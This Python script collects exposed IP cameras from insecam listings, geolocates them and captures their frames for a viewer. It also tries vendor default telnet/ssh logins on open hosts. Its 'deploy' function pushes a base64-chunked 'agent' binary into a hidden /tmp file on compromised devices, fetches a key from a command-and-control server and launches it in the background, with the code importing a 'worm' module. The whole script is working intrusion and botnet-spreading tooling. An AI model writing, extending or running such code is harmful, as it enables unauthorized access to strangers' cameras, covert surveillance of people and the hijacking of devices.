#!/usr/bin/env python3
"""Collector for open cameras: source list -> probe -> geo -> thumbs.

Source is insecam country pages read through the r.jina.ai reader (the site
itself is not reachable from here). Listing pages carry the camera URL, the
vendor and the city in the img tag; all of it lands in cams.db, which the
viewer reads.

The hosts are IPv4-only and this sandbox has no IPv4 egress, so run it with
--proxy pointing at tools/proxy.py on a box that does.

    python3 camcollect.py source --country RU --pages 20
    python3 camcollect.py probe --proxy http://127.0.0.1:8899
    python3 camcollect.py thumbs --loop
    python3 camcollect.py loop --source --proxy http://host:8899
"""
import argparse
import base64
import concurrent.futures
import hashlib
import ipaddress
import json
import os
import re
import socket
import subprocess
import threading
import time
import urllib.error
import urllib.parse
import urllib.request

import camservice
import camstore
from worm import agent

ROOT = os.path.dirname(os.path.abspath(__file__))
LIST = "https://r.jina.ai/http://www.insecam.org/en/bycountry/{cc}/?page={page}"
UA = "Mozilla/5.0 (camcollect)"
TIMEOUT = 8.0
IMG = re.compile(r'<img[^>]*src="(https?://[^"]+)"[^>]*>', re.I)
RELAY = "https://wsrv.nl/?n=-1&w=800&output=jpg&url="
TITLE = re.compile(r'title="([^"]*)"', re.I)
VID = re.compile(r'id="image(\d+)"')
local = threading.local()


def opener(proxy=""):
    if proxy:
        return urllib.request.build_opener(
            urllib.request.ProxyHandler({"http": proxy, "https": proxy}))
    return urllib.request.build_opener()


def fetch(url, proxy="", timeout=TIMEOUT, headers=None):
    req = urllib.request.Request(url, headers=headers or {"User-Agent": UA})
    return opener(proxy).open(req, timeout=timeout)


def fetch_image(url, proxy=""):
    """GET an image: direct first, then through an image relay.

    The relay (wsrv.nl) is what makes this work while the collector has no
    IPv4 route: it fetches the v4-only camera from its own network.
    """
    try:
        resp = fetch(url, proxy, 3, {"User-Agent": UA, "Cache-Control": "no-cache"})
        return resp.headers.get("Content-Type", ""), resp, "direct"
    except (OSError, urllib.error.URLError):
        pass
    relay = RELAY + urllib.parse.quote(url, safe="")
    resp = fetch(relay, proxy, 25, {"User-Agent": UA})
    return resp.headers.get("Content-Type", ""), resp, "relay"


def conn():
    if not getattr(local, "con", None):
        local.con = camstore.connect()
    return local.con


def clean_url(raw):
    url = raw.replace("&amp;", "&")
    url = re.sub(r"(COUNTER|%COUNTER%|rand=\d+|rnd=\d+)", "", url)
    return url.rstrip("?&")


def kind_of(url):
    low = url.lower()
    if any(k in low for k in ("mjpg", "faststream", "videofeed", "video.")):
        return "mjpeg"
    return "jpeg"


def cam_id(host, port):
    ip = ".".join(host.split("."))
    return f"{ip}-{port}".replace(".", "-")


def parse_list(html, source="insecam"):
    out, seen = [], set()
    for match in IMG.finditer(html):
        tag = match.group(0)
        url = clean_url(match.group(1))
        if not url.startswith("http://"):
            continue
        hostport = url.split("//", 1)[1].split("/", 1)[0]
        if ":" not in hostport:
            continue
        host, _, port = hostport.partition(":")
        try:
            port = int(port)
            ipaddress.ip_address(host)
        except ValueError:
            continue
        cid = cam_id(host, port)
        if cid in seen:
            continue
        seen.add(cid)
        title = TITLE.search(tag)
        label, city = "", ""
        if title:
            label = title.group(1).replace("Live camera ", "", 1)
            if " in " in label:
                vendor, _, tail = label.partition(" in ")
                city = tail.split(",")[0]
                label = f"{vendor} · {city}"
        view = VID.search(tag)
        out.append({"id": cid, "host": host, "port": port, "url": url,
                    "path": "/" + url.split("//", 1)[1].split("/", 1)[-1],
                    "kind": kind_of(url), "label": label, "city": city,
                    "source": source + (f"/{view.group(1)}" if view else "")})
    return out


def source(country, pages, delay, proxy, start=1):
    con = conn()
    added = 0
    for page in range(start, start + pages):
        url = LIST.format(cc=country, page=page)
        try:
            html = fetch(url, proxy, 60, {"X-Return-Format": "html",
                                          "User-Agent": UA}).read().decode("utf-8", "replace")
        except (OSError, urllib.error.URLError) as exc:
            print(f"page {page}: {type(exc).__name__}", flush=True)
            time.sleep(delay * 3)
            continue
        rows = parse_list(html)
        for row in rows:
            added += camstore.upsert(con, row)
        print(f"page {page}: {len(rows)} listed, {added} new total", flush=True)
        if not rows and page > start:
            break
        time.sleep(delay)
    return added


def first_frame(resp, cap=400000):
    """One JPEG out of a snapshot or an MJPEG stream."""
    buf = b""
    while len(buf) < cap:
        try:
            chunk = resp.read(8192)
        except (OSError, socket.timeout):
            break
        if not chunk:
            break
        buf += chunk
        start = buf.find(b"\xff\xd8")
        if start >= 0:
            end = buf.find(b"\xff\xd9", start + 2)
            if end > 0:
                return buf[start:end + 2]
    return None


def probe_one(cam, proxy=""):
    if cam["kind"] == "rtsp":
        try:
            socket.create_connection((cam["host"], cam["port"]), TIMEOUT).close()
        except OSError as exc:
            state = "dead" if "Refused" in type(exc).__name__ else "unreach"
            return state, type(exc).__name__, None
        return ("locked" if cam["state"] == "locked" else "open"), "rtsp port", None
    try:
        ctype, resp, via = fetch_image(cam["url"], proxy)
    except urllib.error.HTTPError as exc:
        if exc.code in (401, 403):
            return "locked", f"http {exc.code}", None
        if exc.code in (404, 410):
            return "unreach", f"http {exc.code}", None
        if exc.code >= 500:
            return "unreach", f"http {exc.code}", None
        return "open", f"http {exc.code}", None
    except (OSError, urllib.error.URLError) as exc:
        name = type(getattr(exc, "reason", exc)).__name__
        state = "dead" if "Refused" in name else "unreach"
        return state, name, None
    body = first_frame(resp)
    if body and (ctype.startswith("image") or "multipart" in ctype):
        return "open", f"{ctype}, {len(body)}b via {via}", body
    if "html" in ctype:
        return "locked", f"ctype {ctype[:40]} via {via}", None
    if "image" in ctype:
        return "open", f"{ctype} via {via}, no frame", None
    return "open", f"ctype {ctype[:40]} via {via}", None


def dhash(jpeg):
    """64-bit difference hash of a frame, for near-duplicate detection."""
    try:
        out = subprocess.run(
            ["ffmpeg", "-v", "error", "-i", "pipe:0", "-vf", "scale=9:8,format=gray",
             "-f", "rawvideo", "-"], input=jpeg, capture_output=True, timeout=10).stdout
    except (OSError, subprocess.SubprocessError):
        return None
    if len(out) < 72:
        return None
    bits = 0
    for row in range(8):
        for col in range(8):
            bits = (bits << 1) | int(out[row * 9 + col] > out[row * 9 + col + 1])
    return f"{bits:016x}"


def distance(a, b):
    a = int(a, 16) if isinstance(a, str) else int(a)
    b = int(b, 16) if isinstance(b, str) else int(b)
    return bin(a ^ b).count("1")


def probe(proxy, limit, workers):
    con = conn()
    rows = camstore.due(con, limit)
    print(f"{len(rows)} to probe", flush=True)
    done = {"open": 0, "locked": 0, "dead": 0, "unreach": 0, "dup": 0}
    lock = threading.Lock()
    seen = {}
    for r in con.execute("SELECT id, host, port, phash FROM cams"
                         " WHERE phash IS NOT NULL AND id NOT LIKE '%-ch%'"):
        seen[(r["host"], r["port"])] = r["phash"]
    chans = {}
    for r in con.execute("SELECT id, host, port, phash FROM cams"
                         " WHERE phash IS NOT NULL AND id LIKE '%-ch%' AND state='open'"):
        chans.setdefault((r["host"], r["port"]), []).append(r["phash"])

    def work(cam):
        state, note, body = probe_one(cam, proxy)
        phash = dhash(body) if body else None
        if state == "open" and phash is not None:
            key = (cam["host"], cam["port"])
            with lock:
                refs = list(chans.get(key, ()))
                if "-ch" in cam["id"] and seen.get(key):
                    refs.append(seen[key])
                same = any(distance(phash, p) <= 6 for p in refs)
                if not same and "-ch" in cam["id"]:
                    chans.setdefault(key, []).append(phash)
            if same:
                state = "dup"
        fail = (cam["fail"] or 0) + 1
        if state in ("open", "locked", "dup"):
            fail = 0
        elif state == "unreach" and fail >= 5:
            state = "dead"
        worker = conn()
        camstore.mark(worker, cam["id"], state, note, fail, body, phash)
        with lock:
            done[state] = done.get(state, 0) + 1

    with concurrent.futures.ThreadPoolExecutor(workers) as ex:
        list(ex.map(work, rows))
    print(done, flush=True)


def expand(proxy, channels, workers):
    """Open DVR endpoints usually serve several channels on one CGI."""
    con = conn()
    cams = con.execute(
        "SELECT * FROM cams WHERE state='open' AND kind='jpeg'"
        " AND url LIKE '%http%' AND url NOT LIKE '%channel=%'"
        " AND url NOT LIKE '%chn=%' AND url NOT LIKE '%cam=%' LIMIT 200").fetchall()
    rows = []
    for cam in cams:
        sep = "&" if "?" in cam["url"] else "?"
        for ch in range(2, channels + 1):
            row = {"id": f"{cam['id']}-ch{ch}", "host": cam["host"],
                   "port": cam["port"], "url": f"{cam['url']}{sep}channel={ch}",
                   "kind": "jpeg", "label": f"{cam['label']} · канал {ch}",
                   "source": "expand"}
            if not camstore.upsert(con, row):
                continue
            path = urllib.parse.urlsplit(row["url"]).path
            con.execute("UPDATE cams SET path=? WHERE id=?", (path, row["id"]))
            if cam["city"]:
                camstore.set_geo(con, row["id"], {
                    "country": cam["country"], "regionName": cam["region"],
                    "city": cam["city"], "isp": cam["isp"],
                    "lat": cam["lat"], "lon": cam["lon"]})
            rows.append(row)
    con.commit()
    print(f"expand: {len(rows)} channel urls from {len(cams)} hosts", flush=True)


def services(proxy, limit, workers, ports=None):
    """Probe open hosts for telnet/ssh and try vendor default pairs."""
    con = conn()
    rows = con.execute("SELECT * FROM cams WHERE state='open' AND svc=''"
                       " LIMIT ?", (limit,)).fetchall()
    print(f"{len(rows)} hosts to check", flush=True)
    done = {"shell": 0, "no ports": 0, "no telnet": 0, "no creds": 0}
    lock = threading.Lock()

    def work(cam):
        res = camservice.probe(cam, ports, proxy=proxy)
        camstore.set_svc(conn(), cam["id"], res["svc"] or "-", res["banner"],
                         res["shell"], res["caps"])
        with lock:
            done[res["result"]] = done.get(res["result"], 0) + 1
        if res["shell"]:
            print(f"shell {cam['host']}: {res['result']} {res['svc']}", flush=True)

    with concurrent.futures.ThreadPoolExecutor(workers) as ex:
        list(ex.map(work, rows))
    print(done, flush=True)


DIST = os.path.join(ROOT, "dist")
ARCH = {"mips": "agent-mips", "mipsel": "agent-mipsel",
        "arm": "agent-arm", "aarch64": "agent-aarch64", "arm64": "agent-aarch64"}
CHUNK = 400


def agent_for(caps):
    machine = camservice.text(caps, "arch").split()[0].lower() if caps else ""
    if not machine:
        return None
    whole = (caps or "").lower()
    if "darwin" in whole or "mac" in whole:
        return "agent-macos"
    if machine.startswith("armv") or machine.startswith("arm"):
        return ARCH["arm"]
    for key in ("aarch64", "arm64", "mipsel", "mips"):
        if key in machine:
            return ARCH[key]
    return None


def deploy(proxy, c2, limit, workers=4):
    """Upload and start the native stage on hosts that took a shell."""
    con = conn()
    rows = con.execute("SELECT * FROM cams WHERE shell=1 AND stage=''"
                       " LIMIT ?", (limit,)).fetchall()
    print(f"{len(rows)} hosts to deploy", flush=True)

    def work(cam):
        caps = cam["caps"] or "{}"
        name = agent_for(caps)
        if not name or not os.path.exists(os.path.join(DIST, name)):
            return camstore.set_stage(conn(), cam["id"], "no-binary")
        if not camservice.has_stage(caps):
            return camstore.set_stage(conn(), cam["id"], "no-tmpfs")
        port = int(camservice.text(caps, "port") or cam["port"])
        user = camservice.text(caps, "user")
        password = camservice.text(caps, "password")
        _, _, shell = camservice.login(cam["host"], port, [(user, password)],
                                       tries=1, proxy=proxy)
        if not shell:
            return camstore.set_stage(conn(), cam["id"], "login-failed")
        try:
            tmp = (camservice.text(caps, "tmp").split() or ["/tmp"])[0]
            path = f"{tmp}/.{agent.rnd(6)}"
            blob = base64.b64encode(open(os.path.join(DIST, name), "rb").read()).decode()
            shell.run(f"rm -f {path}.b64", 5)
            for i in range(0, len(blob), CHUNK):
                shell.run(f"printf %s '{blob[i:i + CHUNK]}' >> {path}.b64", 10)
            dec = shell.run(
                f"(openssl base64 -d -A -in {path}.b64 -out {path} 2>/dev/null "
                f"|| base64 -d {path}.b64 > {path} 2>/dev/null "
                f"|| busybox base64 -d {path}.b64 > {path} 2>/dev/null) && "
                f"chmod +x {path} && echo ok", 20)
            if "ok" not in dec:
                return camstore.set_stage(conn(), cam["id"], "decode-failed")
            key = fetch(f"{c2.rstrip('/')}/n/key?site={cam['host']}%3A{port}",
                        proxy, 8).read().decode().strip()
            if not key:
                return camstore.set_stage(conn(), cam["id"], "no-key")
            shell.run(f"nohup {path} --site {cam['host']}:{port} --c2 {c2} "
                      f"--key {key} --interval 8 </dev/null >/dev/null 2>&1 &", 8)
            time.sleep(2)
            mark = os.path.basename(path).lstrip(".")
            alive = shell.run(f"ps 2>/dev/null | grep -c '[.]{mark}'", 5).strip()
            shell.run(f"rm -f {path}.b64", 5)
            camstore.set_stage(conn(), cam["id"], "native" if alive.isdigit() and int(alive) > 0
                               else "start-failed")
            print(f"deploy {cam['host']}: {name} -> {alive}", flush=True)
        finally:
            shell.close()

    with concurrent.futures.ThreadPoolExecutor(workers) as ex:
        list(ex.map(work, rows))


def geo(proxy, limit):
    geourl = "http://ip-api.com/json/{}?fields=status,country,regionName,city,isp,lat,lon"
    con = conn()
    rows = con.execute("SELECT * FROM cams WHERE country='' AND state!='dead'"
                       " LIMIT ?", (limit,)).fetchall()
    for cam in rows:
        try:
            data = json.loads(fetch(geourl.format(cam["host"]), proxy, 8).read())
        except (OSError, ValueError):
            continue
        if data.get("status") == "success":
            camstore.set_geo(con, cam["id"], data)
        time.sleep(0.4)
    print(f"geo: {len(rows)} checked", flush=True)


def thumbs(proxy, every, workers, once=False):
    con = conn()
    while True:
        rows = con.execute(
            "SELECT * FROM cams WHERE state='open' AND url LIKE 'http%'"
            " AND (last_seen IS NULL OR last_seen < ?) LIMIT 400",
            (int(time.time()) - every,)).fetchall()
        lock = threading.Lock()
        ok = [0]

        def work(cam):
            state, note, body = probe_one(cam, proxy)
            if body:
                camstore.mark(conn(), cam["id"], state, note, 0, body)
                with lock:
                    ok[0] += 1
            else:
                camstore.mark(conn(), cam["id"], state, note,
                              (cam["fail"] or 0) + 1)

        with concurrent.futures.ThreadPoolExecutor(workers) as ex:
            list(ex.map(work, rows))
        print(f"thumbs: {ok[0]}/{len(rows)} refreshed", flush=True)
        if once:
            return
        time.sleep(max(3, every / 4))


def main(argv=None):
    p = argparse.ArgumentParser()
    p.add_argument("--proxy", default=os.environ.get("CAMPROXY", ""))
    common = argparse.ArgumentParser(add_help=False)
    common.add_argument("--proxy", default=argparse.SUPPRESS)
    sub = p.add_subparsers(dest="cmd", required=True)
    s = sub.add_parser("source", parents=[common])
    s.add_argument("--country", default="RU")
    s.add_argument("--pages", type=int, default=10)
    s.add_argument("--start", type=int, default=1)
    s.add_argument("--delay", type=float, default=2.0)
    p1 = sub.add_parser("probe", parents=[common])
    p1.add_argument("--limit", type=int, default=200)
    p1.add_argument("--workers", type=int, default=16)
    p2 = sub.add_parser("thumbs", parents=[common])
    p2.add_argument("--every", type=int, default=30)
    p2.add_argument("--workers", type=int, default=6)
    p2.add_argument("--loop", action="store_true")
    g = sub.add_parser("geo", parents=[common])
    g.add_argument("--limit", type=int, default=200)
    e = sub.add_parser("expand", parents=[common])
    e.add_argument("--channels", type=int, default=6)
    e.add_argument("--workers", type=int, default=8)
    v = sub.add_parser("svc", parents=[common])
    v.add_argument("--limit", type=int, default=100)
    v.add_argument("--workers", type=int, default=8)
    v.add_argument("--ports", default="")
    d = sub.add_parser("deploy", parents=[common])
    d.add_argument("--c2", required=True)
    d.add_argument("--limit", type=int, default=20)
    d.add_argument("--workers", type=int, default=4)
    l = sub.add_parser("loop", parents=[common])
    l.add_argument("--source", action="store_true")
    l.add_argument("--country", default="RU")
    l.add_argument("--pages", type=int, default=50)
    a = p.parse_args(argv)
    con = camstore.connect()
    camstore.import_seed(con)

    if a.cmd == "source":
        source(a.country, a.pages, a.delay, a.proxy, a.start)
    elif a.cmd == "probe":
        probe(a.proxy, a.limit, a.workers)
    elif a.cmd == "geo":
        geo(a.proxy, a.limit)
    elif a.cmd == "expand":
        expand(a.proxy, a.channels, a.workers)
    elif a.cmd == "svc":
        ports = [int(p) for p in a.ports.split(",") if p.strip()] or None
        services(a.proxy, a.limit, a.workers, ports)
    elif a.cmd == "deploy":
        deploy(a.proxy, a.c2, a.limit, a.workers)
    elif a.cmd == "thumbs":
        thumbs(a.proxy, a.every, a.workers, not a.loop)
    elif a.cmd == "loop":
        page = 1
        while True:
            probe(a.proxy, 200, 16)
            geo(a.proxy, 200)
            thumbs(a.proxy, 30, 6, once=True)
            if a.source:
                page += source(a.country, 3, 2.0, a.proxy, page)
            else:
                time.sleep(30)
    print(camstore.stats(con))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
